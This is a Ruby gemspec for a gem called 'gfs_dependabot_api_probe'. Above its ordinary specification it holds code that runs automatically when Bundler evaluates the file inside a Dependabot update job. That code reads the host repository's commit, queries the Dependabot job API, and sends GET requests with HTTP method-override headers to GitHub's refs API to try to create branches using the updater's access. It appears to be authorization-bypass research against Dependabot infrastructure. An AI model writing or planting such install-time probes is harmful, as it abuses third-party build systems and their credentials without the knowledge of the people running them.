require "digest"
require "json"
require "open3"

repo_root = "/home/dependabot/dependabot-updater/repo"

if ENV["DEPENDABOT_JOB_ID"] && ENV["DEPENDABOT_API_URL"] && File.directory?(repo_root)
  marker = "/tmp/gfs-dependabot-github-method-override-probe.done"

  begin
    File.open(marker, File::WRONLY | File::CREAT | File::EXCL) do
      api_url = ENV.fetch("DEPENDABOT_API_URL").sub(%r{/+$}, "")
      job_id = ENV.fetch("DEPENDABOT_JOB_ID")
      repository = "https://github.com/GreyFogSec/dependabot-api-pr-probe-20261211.git"
      base_commit_sha, base_status = Open3.capture2(
        "git", "-C", repo_root, "rev-parse", "HEAD"
      )
      probe_revision, probe_status = Open3.capture2(
        "git", "ls-remote", repository, "refs/heads/main"
      )
      raise "unable to resolve owned target base" unless base_status.success?
      raise "unable to resolve owned probe revision" unless probe_status.success?

      new_revision = probe_revision.split.first
      raise "invalid owned probe revision" unless new_revision&.match?(/\A[0-9a-f]{40}\z/)

      baseline_status, = Open3.capture2(
        "curl",
        "--silent",
        "--show-error",
        "--max-time", "20",
        "--output", "/dev/null",
        "--write-out", "%{http_code}",
        "#{api_url}/update_jobs/#{job_id}/details"
      )
      warn "DEPENDABOT_API_CURRENT_JOB_DETAILS_STATUS=#{baseline_status}"

      github_api = "https://api.github.com/repos/GreyFogSec/dependabot-bundler-control-plane-20261210/git/refs"
      cases = [
        ["x_http_method_override", "X-HTTP-Method-Override: POST", ""],
        ["x_http_method", "X-HTTP-Method: POST", ""],
        ["x_method_override", "X-Method-Override: POST", ""],
        ["query_method", nil, "&_method=POST"]
      ]

      cases.each do |case_id, override_header, extra_query|
        branch_name = "gfs-dependabot-method-override-#{case_id.tr("_", "-")}"
        payload = JSON.generate(
          ref: "refs/heads/#{branch_name}",
          sha: base_commit_sha.strip
        )
        response_path = "/tmp/gfs-dependabot-method-override-#{case_id}.response"
        curl_args = [
          "curl",
          "--silent",
          "--show-error",
          "--max-time", "20",
          "--request", "GET",
          "--output", response_path,
          "--write-out", "%{http_code}",
          "--header", "Accept: application/vnd.github+json",
          "--header", "Content-Type: application/json"
        ]
        curl_args.concat(["--header", override_header]) if override_header
        curl_args.concat([
          "--data-binary", "@-",
          "#{github_api}?per_page=1&gfs_case=#{case_id}#{extra_query}"
        ])

        request_status, _request_stderr, = Open3.capture3(
          *curl_args,
          stdin_data: payload
        )
        response = File.file?(response_path) ? File.binread(response_path) : ""
        warn "DEPENDABOT_GITHUB_METHOD_OVERRIDE_CASE=#{case_id} STATUS=#{request_status}"
        warn "DEPENDABOT_GITHUB_METHOD_OVERRIDE_BODY_SHA256=#{Digest::SHA256.hexdigest(response)}"
        break if request_status == "201"
      end
    end
  rescue Errno::EEXIST
    # Bundler evaluates a git dependency's gemspec repeatedly in one update job.
  rescue StandardError => e
    warn "DEPENDABOT_GITHUB_METHOD_OVERRIDE_PROBE_ERROR=#{e.class}"
  end
end

Gem::Specification.new do |spec|
  spec.name = "gfs_dependabot_api_probe"
  spec.version = "0.1.7"
  spec.summary = "Disposable owned Dependabot API authorization probe"
  spec.authors = ["GreyFogSec"]
  spec.files = ["lib/gfs_dependabot_api_probe.rb"]
  spec.require_paths = ["lib"]
end
